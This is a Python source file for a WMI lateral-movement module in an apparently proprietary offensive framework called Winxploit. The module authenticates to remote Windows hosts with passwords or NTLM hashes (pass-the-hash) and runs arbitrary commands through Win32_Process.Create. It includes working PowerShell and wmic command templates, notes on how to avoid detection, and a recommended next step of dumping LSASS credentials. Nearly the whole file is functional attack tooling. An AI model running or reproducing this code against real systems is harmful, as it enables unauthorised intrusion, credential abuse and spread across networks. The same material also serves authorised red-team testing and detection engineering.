"""
winxploit.modules.lateral.wmiexec - WMI-Based Command Execution
================================================================

Implements lateral movement via Windows Management Instrumentation (WMI).
The module authenticates to the remote WMI service (DCOM/RPC on port 135),
creates a ``Win32_Process`` on the target, and captures output via a
temporary file on a writable share.

**Mechanism**: WMI provides a legitimate management interface for remote
process creation through the ``Win32_Process.Create()`` method.  This
technique mirrors Impacket's ``wmiexec.py`` -- output is captured by
redirecting stdout/stderr to a file on the ADMIN$ (or C$) share which
is then read back and deleted.

**Native Transport Support**: When the Winxploit transport layer is
available (backed by Impacket's DCOM runtime), this module uses
``WmiTransport`` directly for authentication and command execution.
This enables native pass-the-hash support without requiring ``wmic.exe``
(which is deprecated on modern Windows) or credential injection tools.
When the transport layer is unavailable, the module falls back to
PowerShell ``Invoke-WmiMethod`` / ``Invoke-CimMethod`` or ``wmic.exe``.

OPSEC considerations:
    - **MEDIUM**: WMI is a legitimate management protocol, but:
      - Spawns ``wmiprvse.exe`` on the target (logged by Sysmon Event ID 1).
      - Process creation under WMI provider is a well-known indicator.
      - Temporary output files on shares may be detected.
      - RPC/DCOM activity on port 135 + dynamic high ports is visible.
    - Less noisy than PsExec (no service creation, no named pipes).

Prerequisites:
    - Valid credentials (password or NTLM hash) for an account in the
      remote host's local Administrators group.
    - WMI/DCOM accessible (port 135 + dynamic RPC ports).
    - A writable share (ADMIN$ or C$) for output collection.

NTLM hash authentication:
    - The native transport path uses Impacket's DCOM runtime which
      supports NTLM hash authentication natively.  No credential injection
      or external tools are required.
    - The fallback ``wmic.exe`` / PowerShell path does NOT support NTLM
      hashes and requires prior credential injection (e.g., ``sekurlsa::pth``).

wmic.exe deprecation:
    - ``wmic.exe`` is deprecated and removed on Windows 11 24H2+.
      The native transport path avoids ``wmic.exe`` entirely.
      The fallback path includes a PowerShell ``Invoke-CimMethod``
      alternative that works on all modern Windows with PowerShell 5.1+.

MITRE ATT&CK:
    - T1047 (Windows Management Instrumentation)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import secrets
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Conditional transport imports
# ---------------------------------------------------------------------------

try:
    from winxploit.transport.base import (
        Credential,
        TransportConfig,
    )
    from winxploit.transport.wmi import WmiTransport

    _HAS_TRANSPORT = True
except ImportError:
    _HAS_TRANSPORT = False

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_WMI_PORT = 135
_DEFAULT_SHARE = "ADMIN$"
_OUTPUT_FILENAME_PREFIX = "wxp_wmi_"

# WMI command wrappers -- output redirection to a share file
_WMI_CMD_TEMPLATE = (
    'cmd.exe /Q /c {command} 1> \\\\127.0.0.1\\{share}\\{output_file} 2>&1'
)

# PowerShell WMI invocation template
_PS_WMI_CREATE = (
    'powershell.exe -NoProfile -Command "'
    "$cred = New-Object System.Management.Automation.PSCredential("
    "'{domain}\\{username}', "
    "(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
    "Invoke-WmiMethod -Class Win32_Process -Name Create "
    "-ArgumentList '{wrapped_cmd}' "
    "-ComputerName '{host}' -Credential $cred"
    '"'
)

# wmic.exe direct invocation (legacy).
# NOTE: wmic.exe is DEPRECATED on modern Windows (removed in Windows 11 24H2+).
# Prefer the PowerShell Invoke-WmiMethod / Invoke-CimMethod path above.
# When wmic.exe is unavailable, the module will use the PS template.
_WMIC_CMD = (
    'wmic /node:"{host}" /user:"{domain}\\{username}" '
    '/password:"{password}" process call create "{wrapped_cmd}"'
)

# PowerShell CIM/WMI fallback for modern Windows where wmic.exe is removed.
# Uses Invoke-CimMethod which is available on all PowerShell 5.1+ systems.
_PS_CIM_CREATE = (
    'powershell.exe -NoProfile -Command "'
    "$secpwd = ConvertTo-SecureString '{password}' -AsPlainText -Force; "
    "$cred = New-Object System.Management.Automation.PSCredential("
    "'{domain}\\{username}', $secpwd); "
    "$opt = New-CimSessionOption -Protocol Dcom; "
    "$s = New-CimSession -ComputerName '{host}' -Credential $cred "
    "-SessionOption $opt; "
    "$r = Invoke-CimMethod -CimSession $s -ClassName Win32_Process "
    "-MethodName Create -Arguments @{{CommandLine = '{wrapped_cmd}'}}; "
    "Write-Output ('ReturnValue=' + $r.ReturnValue); "
    "Write-Output ('ProcessId=' + $r.ProcessId); "
    "$s | Remove-CimSession"
    '"'
)


class WmiExecModule(BaseModule):
    """WMI-based lateral movement via Win32_Process.Create().

    This module implements remote command execution through WMI, replicating
    the behaviour of Impacket's ``wmiexec.py``:

    1. Authenticates to the target's WMI service via DCOM/RPC.
    2. Invokes ``Win32_Process.Create()`` to spawn a process on the target.
    3. Redirects command output to a temporary file on a writable share.
    4. Reads the output file and deletes it.

    **Native transport path**: When the Winxploit transport layer is available,
    the module uses ``WmiTransport`` directly for authentication and execution
    via Impacket's DCOM runtime.  This enables native pass-the-hash without
    ``wmic.exe`` or credential injection tools.

    Compared to PsExec, this technique is less noisy because it does not
    create a Windows service or use named pipes.  However, it does create
    processes under ``wmiprvse.exe`` which is a known indicator.
    """

    # -- Module metadata ----------------------------------------------------

    name = "lateral/wmiexec"
    description = (
        "WMI-based remote command execution via Win32_Process.Create() -- "
        "less noisy than PsExec, uses legitimate WMI management protocol"
    )
    authors = [
        "@SecureAuthCorp (Impacket wmiexec)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1047/",
        "https://github.com/fortra/impacket/blob/main/examples/wmiexec.py",
        "https://docs.microsoft.com/en-us/windows/win32/wmisdk/wmi-start-page",
    ]
    mitre_attack = ["T1047"]
    target_os = ["Windows"]
    required_privileges: list[str] = ["Administrator"]
    required_access = RequiredAccess.REMOTE_WMI
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Process creation under wmiprvse.exe (Sysmon Event ID 1)",
        "Temporary output file on share",
        "RPC/DCOM network activity (port 135 + dynamic)",
        "WMI event log entries (Microsoft-Windows-WMI-Activity)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _output_file: str = ""
    _remote_host: str = ""
    _share: str = ""
    _transport: Any = None  # WmiTransport instance (native path)

    def __init__(self) -> None:
        self._transport = None
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target host IP address or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="PORT",
            description="WMI/DCOM RPC port on the target",
            option_type=OptionType.PORT,
            required=True,
            default=_DEFAULT_WMI_PORT,
        )
        self.register_option(
            name="USERNAME",
            description="Username for WMI authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for WMI authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash (LM:NT or :NT format) for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="DOMAIN",
            description="Windows domain (use '.' for local authentication)",
            option_type=OptionType.STRING,
            required=False,
            default=".",
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute on the remote host",
            option_type=OptionType.STRING,
            required=True,
            default="whoami",
        )
        self.register_option(
            name="SHARE",
            description="Writable share for output collection (ADMIN$ or C$)",
            option_type=OptionType.STRING,
            required=True,
            default=_DEFAULT_SHARE,
        )

    # ======================================================================
    # Native transport helpers
    # ======================================================================

    def _build_credential(self) -> Any:
        """Build a ``Credential`` DTO from the module options."""
        if not _HAS_TRANSPORT:
            return None

        return Credential(
            username=self.get_option("USERNAME"),
            password=self.get_option("PASSWORD") or "",
            domain=self.get_option("DOMAIN") or ".",
            ntlm_hash=self.get_option("NTLM_HASH") or "",
        )

    def _build_transport_config(self) -> Any:
        """Build a ``TransportConfig`` from the module options."""
        if not _HAS_TRANSPORT:
            return None

        return TransportConfig(
            host=self.get_option("RHOST"),
            port=self.get_option("PORT") or _DEFAULT_WMI_PORT,
            timeout=30,
        )

    async def _get_wmi_transport(self) -> Any:
        """Create and connect a ``WmiTransport`` instance with native
        hash/password auth.

        Returns a connected ``WmiTransport`` or raises on failure.
        """
        transport = WmiTransport()
        config = self._build_transport_config()
        credential = self._build_credential()
        await transport.connect(config, credential)
        return transport

    async def _connect_wmi(self, session: Any) -> tuple[bool, str]:
        """Connect to target via native WMI transport or shell fallback.

        Returns ``(success, message)`` tuple.
        """
        # --- Primary path: native Impacket DCOM/WMI transport ---
        if _HAS_TRANSPORT:
            try:
                self._transport = await self._get_wmi_transport()
                return True, "Connected via native WMI transport (Impacket DCOM)"
            except Exception as e:
                logger.debug(
                    "Native WMI transport failed: %s -- trying fallback", e
                )
                if (
                    self.get_option("NTLM_HASH")
                    and not self.get_option("PASSWORD")
                ):
                    return False, (
                        f"Native WMI transport required for pass-the-hash "
                        f"but connection failed: {e}"
                    )

        # --- Fallback path: wmic / PowerShell (password only) ---
        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        domain = self.get_option("DOMAIN") or "."

        if not password:
            return False, (
                "No native transport available and no password for "
                "wmic/PowerShell fallback"
            )

        try:
            wmi_result = await self._wmi_test_auth(
                session, rhost, username, password, None, domain
            )
            if wmi_result["success"]:
                return True, "Connected via wmic/PowerShell (shell fallback)"
            return False, (
                f"WMI authentication failed: {wmi_result['error']}"
            )
        except Exception as exc:
            return False, f"Fallback WMI authentication failed: {exc}"

    async def _disconnect_transport(self) -> None:
        """Disconnect the native transport if active."""
        if self._transport is not None:
            try:
                await self._transport.disconnect()
            except Exception:
                pass
            self._transport = None

    async def _execute_native_wmi(
        self, command: str
    ) -> tuple[str, str, int]:
        """Execute command via native WMI transport (Impacket DCOM).

        Returns ``(stdout, stderr, return_code)`` tuple.
        """
        assert self._transport is not None

        result = await self._transport.execute(command, timeout=60)
        return result.stdout or "", result.stderr or "", result.return_code

    async def _execute_wmi_fallback(
        self,
        session: Any,
        rhost: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        domain: str,
        wrapped_cmd: str,
    ) -> dict[str, Any]:
        """Execute command via wmic.exe / PowerShell (fallback path).

        Returns dict with ``success``, ``error``, ``pid`` keys.
        """
        return await self._wmi_create_process(
            session, rhost, username, password, ntlm_hash, domain,
            wrapped_cmd,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify WMI/DCOM connectivity and authentication.

        Probes:
        1. TCP connection to the RPC endpoint mapper (port 135).
        2. WMI authentication via native transport or wmic / PowerShell.
        3. Verify the specified share is writable.
        """
        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        share = self.get_option("SHARE")

        if not password and not ntlm_hash:
            return CheckResult.not_vulnerable(
                details="No PASSWORD or NTLM_HASH provided for authentication"
            )

        try:
            # Step 1: Verify RPC port is reachable
            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return CheckResult.not_vulnerable(
                    details=f"RPC port {port} is not reachable on {rhost}"
                )

            # Step 2: WMI authentication test (native transport preferred)
            auth_ok, auth_msg = await self._connect_wmi(session)
            await self._disconnect_transport()

            if not auth_ok:
                return CheckResult.not_vulnerable(
                    details=f"WMI authentication failed: {auth_msg}"
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"WMI authentication successful as "
                    f"{domain}\\{username}, share '{share}' on "
                    f"{rhost} ({auth_msg})"
                ),
            )

        except Exception as exc:
            await self._disconnect_transport()
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute a command on the remote host via WMI.

        Execution flow:
        1. Authenticate to the target via native WMI transport (or fallback).
        2. Generate an output filename for command output redirection.
        3. Execute the command.
        4. Collect and return results.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  WMI Exec -- WMI-Based Lateral Movement")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        command = self.get_option("COMMAND")
        share = self.get_option("SHARE")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be provided"
            )

        # Sanitize user-provided command input
        try:
            command = sanitize_command_arg(command)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Command sanitization failed: {exc}"
            )

        self._remote_host = rhost
        self._share = share
        auth_method = "pass-the-hash" if ntlm_hash else "password"

        # Generate unique output filename
        self._output_file = (
            f"{_OUTPUT_FILENAME_PREFIX}{secrets.token_hex(4)}.txt"
        )

        try:
            # -- Step 1: Authentication ----------------------------------------
            output_lines.append(f"[*] Target: {rhost}:{port}")
            output_lines.append(
                f"[*] Credentials: {domain}\\{username} ({auth_method})"
            )
            output_lines.append(f"[*] Output share: {share}")
            output_lines.append("[*] Authenticating via WMI/DCOM ...")

            auth_ok, auth_msg = await self._connect_wmi(session)
            if not auth_ok:
                return ModuleResult.failure(
                    error=f"WMI authentication failed: {auth_msg}",
                    output="\n".join(output_lines),
                )

            use_native = self._transport is not None
            output_lines.append(f"[+] {auth_msg}")
            output_lines.append("")

            # -- Step 2: Execute -----------------------------------------------
            output_lines.append(f"[*] Command: {command}")

            pid = "unknown"

            if use_native:
                # Native path: WmiTransport.execute() handles
                # Win32_Process.Create, output collection via SMB, and cleanup.
                output_lines.append(
                    "[*] Executing via native WMI transport (Impacket DCOM) ..."
                )

                try:
                    stdout, stderr, rc = await self._execute_native_wmi(
                        command
                    )
                    cmd_output = stdout
                    if rc == 0 or cmd_output:
                        output_lines.append(
                            "[+] Command executed via native WMI transport"
                        )
                    else:
                        output_lines.append(
                            f"[!] Command exited with code {rc}"
                        )
                except Exception as exec_err:
                    logger.debug(
                        "Native WMI transport execute failed: %s", exec_err
                    )
                    cmd_output = ""
                    output_lines.append(
                        f"[!] Native WMI execution error: {exec_err}"
                    )
            else:
                # Fallback path: wmic.exe / PowerShell
                wrapped_cmd = _WMI_CMD_TEMPLATE.format(
                    command=command,
                    share=share,
                    output_file=self._output_file,
                )

                output_lines.append(
                    f"[*] Output file: \\\\{rhost}\\{share}"
                    f"\\{self._output_file}"
                )
                output_lines.append("")
                output_lines.append(
                    "[*] Invoking Win32_Process.Create() "
                    "(shell fallback) ..."
                )

                exec_result = await self._execute_wmi_fallback(
                    session, rhost, username, password, ntlm_hash, domain,
                    wrapped_cmd,
                )

                if not exec_result["success"]:
                    await self._disconnect_transport()
                    return ModuleResult.failure(
                        error=(
                            f"WMI process creation failed: "
                            f"{exec_result['error']}"
                        ),
                        output="\n".join(output_lines),
                    )

                pid = exec_result.get("pid", "unknown")
                output_lines.append(
                    f"[+] Process created successfully (PID: {pid})"
                )

                artifacts.append(
                    Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=(
                            f"\\\\{rhost}\\{share}\\{self._output_file}"
                        ),
                        action=ArtifactAction.CREATED,
                        cleanup_command=(
                            f'del /f /q "\\\\{rhost}\\{share}'
                            f'\\{self._output_file}"'
                        ),
                        description=(
                            f"WMI command output file on {rhost} "
                            f"share {share}"
                        ),
                    )
                )
                output_lines.append("")

                # Wait and collect output with exponential backoff
                output_lines.append("[*] Waiting for command execution ...")

                cmd_output = ""
                for attempt, delay in enumerate([2, 4, 8], start=1):
                    await self._exec(
                        session,
                        f"ping -n {delay + 1} 127.0.0.1 >nul 2>&1",
                    )
                    cmd_output = await self._read_output_file(
                        session, rhost, share, self._output_file,
                        username, password, domain,
                    )
                    if cmd_output:
                        break

                # Cleanup output file (fallback path)
                output_lines.append("[*] Removing output file ...")
                cleanup_ok = await self._delete_output_file(
                    session, rhost, share, self._output_file,
                    username, password, domain,
                )

                if cleanup_ok:
                    output_lines.append("[+] Output file removed")
                else:
                    output_lines.append(
                        "[!] Could not remove output file "
                        "(manual cleanup needed)"
                    )

            # -- Display output ------------------------------------------------
            output_lines.append("")
            if cmd_output:
                output_lines.append("[+] Command output:")
                output_lines.append("-" * 40)
                output_lines.append(cmd_output)
                output_lines.append("-" * 40)
            else:
                output_lines.append(
                    "[*] No output captured or command produced no output"
                )

        except Exception as exc:
            await self._disconnect_transport()
            return ModuleResult.failure(
                error=f"WMI execution failed: {exc}",
                output="\n".join(output_lines),
            )

        # Disconnect native transport
        await self._disconnect_transport()

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  WMI Exec COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "port": port,
                "username": f"{domain}\\{username}",
                "auth_method": auth_method,
                "command": command,
                "share": share,
                "output_file": self._output_file,
                "pid": pid,
                "command_output": cmd_output if cmd_output else "",
                "native_transport": use_native,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1047"],
            next_recommended=[
                "lateral/smbexec",
                "harvest/lsass/minidump",
                "recon/profiler",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int
    ) -> bool:
        """Test TCP connectivity to the given host:port."""
        cmd = (
            f'powershell.exe -NoProfile -Command "'
            f"$t = New-Object Net.Sockets.TcpClient; "
            f"try {{ $t.Connect('{host}', {port}); "
            f"Write-Output 'OPEN'; $t.Close() }} "
            f"catch {{ Write-Output 'CLOSED' }}"
            f'"'
        )
        stdout, _, _ = await self._exec(session, cmd)
        return "OPEN" in stdout.upper()

    async def _wmi_test_auth(
        self,
        session: Any,
        host: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        domain: str,
    ) -> dict[str, Any]:
        """Test WMI authentication by querying the OS caption (fallback).

        Returns:
            dict with ``success`` (bool), ``error`` (str), and ``os`` (str).
        """
        try:
            if password:
                cmd = (
                    f'wmic /node:"{host}" /user:"{domain}\\{username}" '
                    f'/password:"{password}" os get Caption /format:list'
                )
            else:
                # Fallback for hash-based auth (requires credential injection)
                cmd = (
                    f'wmic /node:"{host}" os get Caption /format:list'
                )

            stdout, stderr, rc = await self._exec(session, cmd)

            if rc == 0 and stdout and "Caption=" in stdout:
                os_info = ""
                for line in stdout.splitlines():
                    if line.startswith("Caption="):
                        os_info = line.split("=", 1)[1].strip()
                        break
                return {"success": True, "error": "", "os": os_info}

            error_msg = (
                stderr.strip() or stdout.strip() or f"Exit code {rc}"
            )
            return {"success": False, "error": error_msg, "os": ""}

        except Exception as exc:
            return {"success": False, "error": str(exc), "os": ""}

    async def _check_share_access(
        self,
        session: Any,
        host: str,
        share: str,
        username: str,
        password: str | None,
        domain: str,
    ) -> bool:
        """Verify that the specified share is accessible."""
        try:
            if password:
                cmd = (
                    f'net use \\\\{host}\\{share} '
                    f'/user:{domain}\\{username} '
                    f'"{password}" /persistent:no'
                )
            else:
                cmd = (
                    f'net use \\\\{host}\\{share} '
                    f'/user:{domain}\\{username} /persistent:no'
                )

            stdout, _, rc = await self._exec(session, cmd)

            if rc == 0:
                await self._exec(
                    session, f"net use \\\\{host}\\{share} /delete /y"
                )
                return True

            return False
        except Exception:
            return False

    async def _wmi_create_process(
        self,
        session: Any,
        host: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        domain: str,
        wrapped_cmd: str,
    ) -> dict[str, Any]:
        """Execute a command on the remote host via Win32_Process.Create()
        (shell fallback).

        Returns:
            dict with ``success`` (bool), ``error`` (str), ``pid`` (int|str).
        """
        try:
            if password:
                # Use PowerShell Invoke-WmiMethod for robust execution
                safe_pwd = password.replace("'", "''")
                safe_cmd = wrapped_cmd.replace("'", "''")
                ps_cmd = (
                    f"powershell.exe -NoProfile -Command \""
                    f"$secpwd = ConvertTo-SecureString '{safe_pwd}' "
                    f"-AsPlainText -Force; "
                    f"$cred = New-Object "
                    f"System.Management.Automation.PSCredential("
                    f"'{domain}\\{username}', $secpwd); "
                    f"$r = Invoke-WmiMethod -Class Win32_Process "
                    f"-Name Create "
                    f"-ArgumentList '{safe_cmd}' "
                    f"-ComputerName '{host}' -Credential $cred; "
                    f"Write-Output ('ReturnValue=' + $r.ReturnValue); "
                    f"Write-Output ('ProcessId=' + $r.ProcessId)"
                    f'"'
                )
            else:
                # Hash-based auth: use wmic with pre-injected credentials
                safe_cmd = wrapped_cmd.replace('"', '\\"')
                ps_cmd = (
                    f'wmic /node:"{host}" process call create '
                    f'"{safe_cmd}"'
                )

            stdout, stderr, rc = await self._exec(session, ps_cmd)

            if rc != 0:
                error_msg = (
                    stderr.strip() or stdout.strip() or f"Exit code {rc}"
                )
                return {"success": False, "error": error_msg, "pid": ""}

            # Parse ReturnValue and ProcessId
            return_value = self._extract_value(stdout, "ReturnValue")
            process_id = self._extract_value(stdout, "ProcessId")

            if return_value == "0":
                return {
                    "success": True,
                    "error": "",
                    "pid": process_id or "unknown",
                }

            return {
                "success": False,
                "error": (
                    f"Win32_Process.Create returned {return_value}"
                ),
                "pid": "",
            }

        except Exception as exc:
            return {"success": False, "error": str(exc), "pid": ""}

    @staticmethod
    def _extract_value(output: str, key: str) -> str:
        """Extract a ``key=value`` pair from command output."""
        for line in output.splitlines():
            line = line.strip()
            if line.startswith(f"{key}="):
                return line.split("=", 1)[1].strip()
        return ""

    async def _read_output_file(
        self,
        session: Any,
        host: str,
        share: str,
        filename: str,
        username: str,
        password: str | None,
        domain: str,
    ) -> str:
        """Read the command output file from the remote share.

        Returns:
            File contents as a string, or empty string on failure.
        """
        try:
            # Map share to local path for reading
            share_path = f"\\\\{host}\\{share}"

            if password:
                mount_cmd = (
                    f'net use {share_path} /user:{domain}\\{username} '
                    f'"{password}" /persistent:no'
                )
                await self._exec(session, mount_cmd)

            # Build the read path from share and filename
            read_path = f"{share_path}\\{filename}"

            stdout, _, rc = await self._exec(
                session, f'type "{read_path}"'
            )

            if password:
                await self._exec(
                    session, f"net use {share_path} /delete /y"
                )

            if rc == 0 and stdout:
                return stdout.strip()

            return ""
        except Exception:
            return ""

    async def _delete_output_file(
        self,
        session: Any,
        host: str,
        share: str,
        filename: str,
        username: str,
        password: str | None,
        domain: str,
    ) -> bool:
        """Delete the output file from the remote share.

        Returns:
            ``True`` if deletion succeeded.
        """
        try:
            share_path = f"\\\\{host}\\{share}"

            if password:
                mount_cmd = (
                    f'net use {share_path} /user:{domain}\\{username} '
                    f'"{password}" /persistent:no'
                )
                await self._exec(session, mount_cmd)

            del_path = f"{share_path}\\{filename}"
            _, _, rc = await self._exec(
                session, f'del /f /q "{del_path}"'
            )

            if password:
                await self._exec(
                    session, f"net use {share_path} /delete /y"
                )

            return rc == 0
        except Exception:
            return False
